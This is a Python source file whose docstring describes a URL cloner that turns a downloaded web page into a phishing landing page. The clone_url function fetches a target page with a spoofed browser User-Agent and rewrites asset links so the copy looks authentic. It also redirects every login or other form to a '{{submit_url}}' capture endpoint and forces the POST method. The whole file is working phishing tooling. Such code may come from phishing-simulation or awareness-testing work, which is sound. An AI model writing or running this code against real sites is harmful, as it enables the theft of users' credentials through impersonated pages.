"""
URL Cloner — Downloads a web page and converts it into a phishing landing page.
"""

import urllib.request
import urllib.parse
import re


def clone_url(url):
    """
    Clone a web page from the given URL.
    Downloads the HTML and converts relative URLs to absolute.
    Returns the modified HTML content ready to use as a landing page.
    """
    try:
        # Parse base URL
        parsed = urllib.parse.urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        
        # Download the page
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        }
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=15) as response:
            html = response.read().decode('utf-8', errors='replace')
        
        # Convert relative URLs to absolute for CSS, images, scripts
        # Fix src attributes
        html = re.sub(
            r'(src=["\'])(?!https?://|data:)(/?)([^"\']+)(["\'])',
            lambda m: f'{m.group(1)}{base_url}{"/" if not m.group(2) else m.group(2)}{m.group(3)}{m.group(4)}',
            html
        )
        
        # Fix href for stylesheets (not for anchors)
        html = re.sub(
            r'(<link[^>]*href=["\'])(?!https?://|data:|#)(/?)([^"\']+)(["\'])',
            lambda m: f'{m.group(1)}{base_url}{"/" if not m.group(2) else m.group(2)}{m.group(3)}{m.group(4)}',
            html
        )
        
        # Fix CSS url() references
        html = re.sub(
            r'(url\(["\']?)(?!https?://|data:)(/?)([^"\')\s]+)(["\']?\))',
            lambda m: f'{m.group(1)}{base_url}{"/" if not m.group(2) else m.group(2)}{m.group(3)}{m.group(4)}',
            html
        )
        
        # Replace all form actions with our capture endpoint
        html = re.sub(
            r'(<form[^>]*action=)["\'][^"\']*["\']',
            r'\1"{{submit_url}}"',
            html,
            flags=re.IGNORECASE
        )
        
        # If no form action found, try to add one to the first form
        if '{{submit_url}}' not in html:
            html = re.sub(
                r'(<form)([^>]*>)',
                r'\1 action="{{submit_url}}" method="POST"\2',
                html,
                count=1,
                flags=re.IGNORECASE
            )
        
        # Ensure form method is POST
        html = re.sub(
            r'(<form[^>]*method=)["\']get["\']',
            r'\1"POST"',
            html,
            flags=re.IGNORECASE
        )
        
        return True, html
        
    except Exception as e:
        return False, f"Failed to clone URL: {str(e)}"
